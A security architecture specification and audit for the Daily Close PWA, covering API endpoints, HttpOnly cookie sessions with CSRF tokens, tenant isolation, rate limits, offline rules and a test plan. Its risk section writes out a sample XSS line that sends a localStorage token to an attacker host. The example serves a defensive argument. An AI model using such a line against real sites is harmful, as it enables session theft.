# PWA API & Security Architecture Specification

> **STATUS: DESIGN ONLY — SPECIFICATION & SECURITY AUDIT**  
> **SCOPE**: Progressive Web App (PWA) client interface, API adapter layer (`/api/v1`), session management, and domain invariants for Daily Close.  
> **AUTHORITY**: Non-negotiable domain rules (Rule 1: Santim integer money; Rule 2: Evidence ladder; Rule 3: Session-driven RLS tenant context; Rule 4: Append-only audit events).

---

## 1. API Endpoint Inventory

The Daily Close PWA is a mobile-first, bilingual interface serving three operational roles:
1. **Public**: Anonymous retailers accessing their single-use statement links (strictly cookieless and token-authenticated).
2. **Cashier**: Authenticated floor operators permitted to view ledger dashboards, overdue follow-up queues, and record credit sales.
3. **Owner**: Authenticated business proprietors permitted all cashier actions plus payment match approvals, match rejections, and credit limit overrides.

### Complete Endpoint Specification

| HTTP Method | API Path | Minimum Role | Request Body / Params | Response Schema | Existing Backend Domain Function |
|---|---|---|---|---|---|
| `POST` | `/api/v1/auth/login` | Public (IP Rate-Limited) | `{"identifier": str, "password": str}` | `{"ok": bool, "user": UserOut}` + sets `dc_session` HttpOnly cookie | `app.kernel.auth.normalize_identifier`, `verify_password`, `create_user_session`, `record_successful_login`, `append_event("auth.api_login")` |
| `POST` | `/api/v1/auth/logout` | Cashier | None | `{"ok": bool}` + clears `dc_session` cookie | `app.kernel.auth.terminate_session`, `append_event("auth.api_logout")` |
| `GET` | `/api/v1/auth/me` | Cashier | None | `{"ok": bool, "user": UserOut}` | Session principal resolution via `app.api.v1.deps._authenticate` |
| `GET` | `/api/v1/dashboard/today` | Cashier | None | `DashboardOut` (totals, overdue aggregate, verified today, top overdue list) | `app.api.v1.queries.build_dashboard`, calling `compute_retailer_balance` across tenant invoices and matches |
| `GET` | `/api/v1/shops/overdue` | Cashier | None | `list[ShopOut]` (ranked by days overdue descending, then balance descending) | `app.api.v1.queries.build_shop_list(overdue_only=True)` |
| `POST` | `/api/v1/sales` | Cashier | `{"shopId": str, "amount": int (santim) / Decimal, "dueInDays": int}` | `{"ok": bool}` | `app.kernel.sales.record_credit_sale`, creating `Invoice(state=OPEN)` and appending `invoice.created` event |
| `GET` | `/api/v1/review-queue` | Cashier (View) | None | `list[ReviewItemOut]` (proposed matches & unmatched lines with evidence ladder metadata) | `app.api.v1.review.list_review_items`, querying `PaymentLine` and `PaymentMatch` |
| `POST` | `/api/v1/review-queue/{line_id}/approve` | **Owner Only** | `{"confirm_differing": bool}` (optional) | `{"ok": bool}` | `app.api.v1.review.approve_item`, calling `guards.assert_confirmable(evidence_level)`, settling invoice, emitting `match.api_confirmed` |
| `POST` | `/api/v1/review-queue/{line_id}/reject` | Cashier | None | `{"ok": bool}` | `app.api.v1.review.reject_item`, updating line to `REJECTED`, emitting `match.api_rejected` |
| `GET` | `/api/v1/public/balances/{token}` | Public (Cookieless) | URL path token | `BalanceOut` (`shopName`, `owed`, `overdue`, `updatedAt`) | `app.kernel.retailer_confirmation.validate_confirmation_token`, `compute_retailer_balance` |
| `POST` | `/api/v1/public/balances/{token}/confirm` | Public (Cookieless) | None | `{"ok": bool}` | `app.kernel.retailer_confirmation.confirm_retailer_balance`, single-use token burn, emitting `retailer.balance_confirmed` (L3 event) |
| `POST` | `/api/v1/public/balances/{token}/dispute` | Public (Cookieless) | `{"reason_code": str, "explanation": str}` | `{"ok": bool}` | `app.kernel.retailer_confirmation.dispute_retailer_balance`, marking invoices `DISPUTED`, emitting `retailer.balance_disputed` |

---

## 2. Authentication Architecture: HttpOnly Session Cookies vs. Bearer Tokens

### The Mandated Standard: Server Sessions in HttpOnly Cookies with CSRF Protection
Authentication for authenticated PWA views (`Cashier` and `Owner`) must exclusively use the backend's existing server session model delivered via a hardened HTTP cookie:
* **Cookie Name**: `dc_session`
* **Directives**:
  * `HttpOnly`: Strictly prevents browser client-side scripts from reading the session secret.
  * `Secure`: Transmitted solely over HTTPS connections.
  * `SameSite=Lax` (or `Strict`): Defends against cross-site request embedding.
  * `Path=/api/`: Scoped exclusively to API endpoints.
* **CSRF Mitigation**: Double-submit synchronizer token pattern.
  * On login or session validation, the server generates a cryptographically signed CSRF token (`app.kernel.auth.generate_csrf_token(session_id, secret_key)`).
  * Safe HTTP methods (`GET`, `HEAD`, `OPTIONS`) proceed without CSRF checks.
  * State-changing HTTP methods (`POST`, `PUT`, `DELETE`) require the client to supply the token in the `X-CSRF-Token` request header.
  * The backend verifies `app.kernel.auth.validate_csrf_token(session.id, header_token, secret_key)`.

### Risk Analysis & Rejection of Bearer Tokens in `localStorage`

While Bearer tokens stored in browser `localStorage` are common in generic Single Page Applications, they introduce catastrophic security vulnerabilities into wholesale financial applications:

```
+-----------------------------------------------------------------------------------+
|                           THREAT COMPARISON MATRIX                                |
+------------------------------------+-----------------------+----------------------+
| Threat Vector                      | LocalStorage (Bearer) | HttpOnly Cookie+CSRF |
+------------------------------------+-----------------------+----------------------+
| Token Exfiltration via XSS         | HIGH RISK (Trivial)   | PROTECTED (Immune)   |
| Persistent Credential Leak on Disk | HIGH RISK (Plaintext) | MITIGATED (Sandbox)  |
| Silent Background Exfiltration     | HIGH RISK             | PROTECTED            |
| CSRF Vulnerability                 | NONE (Headers manual) | PROTECTED (via Token)|
| Session Revocation Control         | CLIENT-DEPENDENT      | INSTANT (Server-side)|
+------------------------------------+-----------------------+----------------------+
```

1. **Catastrophic Exposure to Cross-Site Scripting (XSS)**:
   * **Mechanism**: JavaScript has unrestricted read access to `window.localStorage`. If any third-party dependency, telemetry script, polyfill, or localized rendering routine contains an injection flaw, an attacker executes `fetch('https://attacker.com/steal?token=' + localStorage.getItem('token'))`.
   * **Consequence**: The attacker gains the bearer credential and can make authenticated requests from anywhere in the world until session expiry, bypassing all client checks.
   * **Cookie Defense**: `HttpOnly` cookies cannot be accessed by `document.cookie` or any script context. Even under total DOM script injection, the credential itself cannot be exfiltrated.
2. **Device-Level Plaintext Persistence**:
   * Mobile browsers store `localStorage` keys and values in unencrypted SQLite or LevelDB databases on the device filesystem.
   * In multi-user handheld environments (shared shop phones, warehouse tablets), local database files can be extracted via ADB or shared profile storage.
3. **Revocation & Inactivity Guarantees**:
   * Server sessions maintain an authoritative state record (`sessions` table) storing `last_active_at`, `created_at`, `ip_address`, and `user_agent`.
   * Idle timeout enforcement (`settings.session_idle_timeout_minutes`) and instantaneous global revocation (`terminate_all_user_sessions`) happen strictly server-side without relying on client cooperation.

---

## 3. Core Domain & Security Invariants

The API adapter and PWA client must strictly enforce the four non-negotiable architectural invariants:

### 3.1. Session-Derived Identity & Tenant Isolation (Rule 3)
* **Zero Client Trust**: The API must never accept `tenant_id`, `role`, or `user_id` as request parameters, URL query terms, or client-crafted headers.
* **Immediate RLS Binding**: Inside the FastAPI dependency pipeline (`deps.py`), immediately upon resolving `dc_session`, the backend must execute:
  ```python
  set_tenant(session, principal.tenant.id)
  ```
  This binds PostgreSQL's Row Level Security session variable (`SET LOCAL app.current_tenant = ...`) before executing any domain query.
* **Role Verification**: Privileged actions (e.g., match approvals) check `principal.user.role == UserRole.OWNER.value`. Cashier attempts yield an immediate `403 Forbidden`.

### 3.2. Match Approvals: Signed Tokens, Idempotency & Differing Amounts
* **Idempotent Transitions**: A match approval must be strictly idempotent. If network retry causes duplicate submissions, the backend recognizes the settled state and returns success without creating double ledger entries.
* **Differing-Amount Safeguard**: In Ethiopian trade, bank transfers often net out partial payments, transaction fees, or multiple deliveries. If `payment_line.amount_santim != invoice.amount_santim`:
  * Approving without explicit opt-in fails with `409 Conflict` (`"Line and invoice amounts differ. Explicit confirmation required."`).
  * The owner must transmit `{"confirm_differing": true}` to accept partial settlement.

### 3.3. Uncompromised Evidence Ladder (L1 to L4)
The evidence ladder is strictly four formal levels defined in `app/kernel/enums.py`:
* **L1 (Licensed Gateway Webhook)**: Cryptographically verified digital payment notification.
* **L2 (Bank / Telebirr Statement Line)**: Statement export from financial institution. *Minimum threshold for auto-confirmation.*
* **L3 (Customer Self-Service Confirmation)**: Cryptographically signed token confirmed by debtor retailer.
* **L4 (Informational Slip / Photo)**: WhatsApp/Telegram screenshot, paper slip photo, or manual note.

```
       [ L1 ] Gateway Webhook (Auto-Confirm Eligible)
       [ L2 ] Bank / Telebirr Statement (Auto-Confirm Eligible)
  ------------------------------------------------------------- CONFIRMABLE THRESHOLD
       [ L3 ] Retailer Signed Self-Service Token
  ============================================================= HARD LEDGER BOUNDARY
       [ L4 ] Screenshot / Cashier Note / Unverified Slip (NEVER CONFIRMED)
```

> **CRITICAL RULE**: L4 entries can **never** be verified or approved as paid.
> Under no circumstances can an L4 item settle an invoice. `guards.assert_confirmable(evidence_level)` raises `ValueError` if an actor attempts to confirm an L4 item. In the UI, L4 items must display `verification: 'unverified'` and flag `receiptPhotoOnFile: true`.

### 3.4. Money Integrity: Integer Santim (Rule 1)
* **Storage & Computation**: All internal fields, database columns, and kernel math operations use integer **santim** (`Santim = int`, 1 ETB = 100 santim).
* **Zero Floats in Kernel**: `validate_santim` strictly rejects Python `float` instances with `TypeError`.
* **API Boundary Conversion**: Inbound API requests convert decimal ETB strings to santim using fixed-point `Decimal` math (`etb_to_santim`). Outbound responses format santim into display strings (`to_etb`, `format_money`) or ETB numbers solely at the presentation edge.

---

## 4. Network Security & Public Link Specification

### 4.1. CORS (Cross-Origin Resource Sharing)
* **Strict Origin Allowlist**: Origins are configured strictly via `settings.cors_allowed_origins`.
* **Wildcard Ban**: A wildcard origin (`*`) combined with `allow_credentials=True` is an invalid configuration rejected at server startup by Pydantic validator (`@field_validator("cors_allowed_origins")`).
* **Allowed Headers**: Explicitly scoped: `Accept`, `Content-Type`, `X-CSRF-Token`, `Authorization`.

### 4.2. Content-Security-Policy (CSP)
Every response carries defense-in-depth security headers via middleware:
```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'; connect-src 'self' https://api.dailyclose.et;
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
```

### 4.3. Rate Limiting Architecture
Rate limiting is enforced at the application layer using sliding-window persistence (`app.kernel.persistent_rate_limit`):
* **Login Route (`/api/v1/auth/login`)**: Max 10 requests per 60 seconds per client IP. Protects against brute-force password guessing.
* **Public Balance Routes (`/api/v1/public/balances/*`)**: Max 10 requests per 60 seconds per client IP. Prevents token enumeration and denial-of-service against unauthenticated endpoints.
* **Exhaustion Response**: Returns `429 Too Many Requests` with `{"detail": "Too many requests. Please wait a minute and try again."}`.

### 4.4. Standardized Error Shapes
All error responses return clean, unprivileged JSON problem details:
```json
{
  "detail": "Descriptive, safe message explaining the error."
}
```
* **No Information Disclosure**: Internal stack traces, database schema names, SQL queries, and UUID enumerations are suppressed.
* **Authentication Errors**: Return `401 Unauthorized` with `WWW-Authenticate: Bearer` (or cookie redirect) and generic `"Invalid credentials."` or `"Invalid or expired session."`.

### 4.5. Public Retailer Link Flow
The public balance link allows small retail shopkeepers to verify their outstanding balance without needing user accounts:
```mermaid
sequenceDiagram
    autonumber
    actor Retailer as Retail Shopkeeper
    participant Browser as Retailer Mobile Browser
    participant API as /api/v1/public/balances
    participant Kernel as Retailer Confirmation Kernel
    participant DB as PostgreSQL (RLS)

    Note over Kernel: Wholesaler issues link:<br/>https://pwa.dailyclose.et/#/shop/{token}
    Retailer->>Browser: Opens SMS/Telegram Link
    Browser->>API: GET /api/v1/public/balances/{token}<br/>(No cookies, No auth headers)
    API->>Kernel: validate_confirmation_token(session, raw_token)
    Kernel->>DB: Hash token SHA-256 & lookup unexpired row
    DB-->>Kernel: Return Retailer Record + Tenant ID
    Kernel->>DB: SET LOCAL app.current_tenant = retailer.tenant_id
    Kernel->>DB: compute_retailer_balance(retailer_id)
    DB-->>API: Balance metrics (owed, overdue, date)
    API-->>Browser: 200 OK BalanceOut JSON
    
    alt Retailer Confirms Balance
        Retailer->>Browser: Clicks "Confirm Balance"
        Browser->>API: POST /api/v1/public/balances/{token}/confirm
        API->>Kernel: confirm_retailer_balance(raw_token)
        Kernel->>DB: Mark token used (single-use burn)
        Kernel->>DB: Append Event: retailer.balance_confirmed (L3 evidence)
        API-->>Browser: 200 OK {"ok": true}
    else Retailer Disputes Balance
        Retailer->>Browser: Clicks "Dispute" (Enters reason)
        Browser->>API: POST /api/v1/public/balances/{token}/dispute
        API->>Kernel: dispute_retailer_balance(raw_token, reason, note)
        Kernel->>DB: Mark token used & mark open invoices DISPUTED
        Kernel->>DB: Append Event: retailer.balance_disputed
        API-->>Browser: 200 OK {"ok": true}
    end
```

* **Token Generation**: High-entropy, cryptographically secure 256-bit random string (`secrets.token_urlsafe(32)`).
* **Hash-at-Rest**: The database stores only the SHA-256 hash (`tokens.hash_token(raw_token)`). Plaintext tokens exist only in transit.
* **Single-Use Burn**: As soon as a confirmation or dispute is recorded, `used_at` is stamped. Subsequent requests with the same token fail with `404 Not Found`.
* **Zero Session State**: Public endpoints reject ambient credentials and set no cookies.

---

## 5. The Offline Rule & Service Worker Storage Boundary

To ensure absolute financial ledger integrity, the PWA strictly adheres to the **Offline Rule**:

```
+-------------------------------------------------------------------------+
|                        PWA STORAGE PARTITIONING                         |
+------------------------------------+------------------------------------+
| CACHE STORAGE (ALLOWED)            | INDEXEDDB / LOCALSTORAGE (FORBIDDEN|
+------------------------------------+------------------------------------+
| - index.html shell                 | - Stored Customer Balances         |
| - Compiled JS / CSS assets         | - Overdue Shop Lists               |
| - Static SVG Icons & Typography    | - Review Queue Items               |
| - Amharic/English Translation Dictionaries - Cached Payment Receipts    |
| - Web App Manifest                 | - Queued Offline Credit Sales      |
+------------------------------------+------------------------------------+
```

1. **Cache the Application Shell Only**:
   * The Service Worker (`public/sw.js`) caches static deployment assets (`index.html`, `index.js`, `index.css`, `manifest.webmanifest`, icons).
   * This enables instantaneous application boot and shell rendering in areas with poor or intermittent 3G/EDGE connectivity.
2. **Never Cache Authenticated Ledger Data**:
   * API paths matching `/api/v1/*` must never be stored in Cache API, IndexedDB, or WebSQL.
   * All API requests are intercepted with a strict **Network-Only** fetch strategy.
   * If the device is offline, the fetch fails immediately and the UI presents an offline status banner.
   * Backend responses emit `Cache-Control: no-store` on all financial endpoints to prevent browser disk caching.
3. **No Offline Writes (Zero Client-Side Outbox)**:
   * **The Risk**: Permitting offline credit sale capture or offline match approval leads to severe business hazards:
     * Sequence gap anomalies in externally issued invoice numbering.
     * Cashiers unknowingly overextending credit limits to delinquent retailers.
     * Conflicting match approvals on records modified or reversed on another device.
   * **The Rule**: Writes require an active, validated connection to the backend. If offline, the "Save Sale" and "Approve" action buttons are disabled with the message: *"Connection required to record transactions."*

---

## 6. Comprehensive Verification Test Suite

A complete security and kernel test suite must validate these guarantees across seven test suites:

```
+----------------------------------------------------------------------------------------+
|                               SECURITY TEST SUITE PLAN                                 |
+---+----------------------+-------------------------------------------------------------+
| # | Test Category        | Specific Invariant Verified                                 |
+---+----------------------+-------------------------------------------------------------+
| 1 | Cross-Tenant         | Tenant A cashier receives 404/403 accessing Tenant B UUIDs. |
| 2 | Role RBAC            | Cashier receives 403 Forbidden attempting /approve.         |
| 3 | CSRF Validation      | Cookie-authenticated POST without X-CSRF-Token yields 403.   |
| 4 | Token Replay         | Used public confirmation token yields 404/410 on 2nd attempt.|
| 5 | Payload Injection    | Extra fields rejected (extra="forbid"); sub-santim rejected.|
| 6 | Rate Limiting        | Request #11 within 60s window returns 429 Too Many Requests.|
| 7 | Ladder Invariants    | L4 approval attempt raises exception; L4 marked unverified. |
+---+----------------------+-------------------------------------------------------------+
```

### Test Case Specifications
1. `test_cross_tenant_isolation_prevents_read_and_write`:
   * Seed Retailer and Invoices in Tenant A and Tenant B.
   * Authenticate as Tenant A Cashier.
   * Attempt `GET /api/v1/shops/{tenant_b_retailer_id}` and `POST /api/v1/sales` targeting Tenant B.
   * Assert response is `404 Not Found`. Assert PostgreSQL RLS blocks row returns.
2. `test_cashier_role_cannot_approve_matches`:
   * Authenticate as user with `role = UserRole.CASHIER`.
   * Attempt `POST /api/v1/review-queue/{line_id}/approve`.
   * Assert response is `403 Forbidden` with detail `"Owner role required for this action."`.
3. `test_cookie_session_requires_valid_csrf_for_mutations`:
   * Send `POST /api/v1/sales` with valid `dc_session` cookie but omitted `X-CSRF-Token`.
   * Assert response is `403 Forbidden`.
   * Re-send with matching `X-CSRF-Token`; assert response is `200 OK`.
4. `test_public_confirmation_token_replay_rejected`:
   * Generate valid retailer confirmation link for an open invoice balance.
   * Send `POST /api/v1/public/balances/{token}/confirm`. Assert `200 OK`.
   * Immediately re-send identical confirmation request.
   * Assert response is `404 Not Found` or `410 Gone`. Assert no duplicate event is appended.
5. `test_schema_injection_and_fractional_santim_rejected`:
   * Send `POST /api/v1/sales` with amount `125.505` (three decimal places). Assert `422 Unprocessable Entity` or `ValueError`.
   * Send payload containing unexpected field `{"shopId": "...", "amount": 100, "dueInDays": 7, "admin": true}`. Assert `422 Unprocessable Entity` (extra field forbidden).
6. `test_login_and_public_rate_limits`:
   * Execute 10 rapid failed login requests from IP `192.168.1.50`.
   * Execute 11th request. Assert status `429 Too Many Requests`.
7. `test_evidence_ladder_l4_approval_blocked`:
   * Create `PaymentLine` with `evidence_level = EvidenceLevel.L4`.
   * Attempt `POST /api/v1/review-queue/{l4_line_id}/approve` as Owner.
   * Assert operation fails with `409 Conflict` or `422 Unprocessable`. Assert state remains `PROPOSED` or `ACCEPTED_UNVERIFIED`. Assert line is never marked `CONFIRMED`.

---

## 7. Code Gap Analysis (Current Implementation vs. Target Design)

The current working implementation was audited against this design specification. The specific deviations and architectural gaps are cataloged below:

### 7.1. Authentication Gap: Bearer Token in `localStorage`
* **Current State**: During the initial PWA connection (`daily-close-pwa/src/api.ts` and `src/main.ts`), authentication was wired using Bearer tokens saved in `localStorage.setItem('dailyclose-token', ...)`. The backend adapter (`app/api/v1/deps.py`) accepts both `Authorization: Bearer <token>` and `dc_session` cookies.
* **Target Design Deviation**: To meet the target design, `src/api.ts` must remove `localStorage` token storage entirely, relying on browser-managed `HttpOnly; SameSite=Lax` cookies, and fetch/inject the `X-CSRF-Token` header on state-modifying requests.

### 7.2. Evidence Ladder & The "L5" Clarification
* **Current State**: The backend domain model (`app/kernel/enums.py`) defines **strictly four evidence levels**: `L1`, `L2`, `L3`, and `L4`. There is no `L5` enum variant in the application logic.
* **Occurrence of "L5" in Code**: The string `"L5"` appears exclusively in `tests/api/test_formatting.py` as a test parameter:
  ```python
  @pytest.mark.parametrize("level", ["L4", "L5", "", None, "l2", "garbage"])
  def test_everything_else_is_unverified(self, level):
      assert verification_for(level) == "unverified"
  ```
  Here `"L5"` is used deliberately as an invalid/unknown input to prove that any level outside `CONFIRMABLE_EVIDENCE_LEVELS` (L1, L2, L3) fails closed to `"unverified"`.
* **Design Alignment**: The domain ladder remains unchanged at four levels. No "L5" exists or should be added.

### 7.3. Money Handling: Float Use at the API Boundary
* **Current State**:
  * **Kernel**: `app/kernel/money.py` strictly uses integer `Santim = int`. Passing a `float` to `validate_santim` immediately raises `TypeError`.
  * **API Layer**: `app/api/v1/schemas.py` defines money fields (`totalOwed`, `amount`, `owed`, `paidToday`) as `float` (ETB). Inbound amounts are parsed with `Decimal` in `app/api/v1/formatting.py` (`etb_to_santim`).
  * **PWA Frontend**: `src/api.ts` types amounts as TypeScript `number`.
* **Target Design Deviation**: While the internal database and kernel calculations are 100% integer santim, the API boundary exposes floats. In a hardened redesign, amounts can be transmitted over JSON either as integer santim (`amountSantim: int`) or as fixed-point decimal strings (`"125.50"`), eliminating IEEE-754 binary floating-point representation across the wire.

### 7.4. Mock vs. Real Subsystems Audit

| Subsystem / Feature | Status | Notes & Evidence |
|---|---|---|
| **PostgreSQL Schema & RLS** | **REAL** | `Base` ORM models, Alembic migrations, tenant isolation policies, and append-only `events` table are fully implemented in `app/kernel/`. |
| **Domain Logic & Invariants** | **REAL** | `app/kernel/sales.py`, `money.py`, `auth.py`, `guards.py`, and `retailer_confirmation.py` run real business calculations. |
| **Backend API Adapter (`/api/v1`)** | **REAL** | `app/api/v1/endpoints.py`, `auth.py`, and `review.py` are live FastAPI routes. 29/29 formatting and rule unit tests pass. |
| **PWA Static Frontend Build** | **REAL** | TypeScript, responsive CSS, Amharic/English dictionaries, and Vite bundling compile cleanly with 0 errors. |
| **PWA Client Data Mode** | **CONFIGURABLE (Default MOCK)** | `daily-close-pwa/src/api.ts` contains `config.mock = import.meta.env.VITE_MOCK_MODE !== 'false'`. In mock mode, API calls resolve against local in-memory fixtures (`mockDashboard`, `mockReviews`, `mockBalances`). When configured with `VITE_MOCK_MODE=false` and a valid `VITE_API_BASE_URL`, it executes live network calls. |
| **Service Worker Caching** | **PARTIAL** | `public/sw.js` caches static app shell files. The offline banner and write-disabling guards need UI binding in `src/main.ts`. |
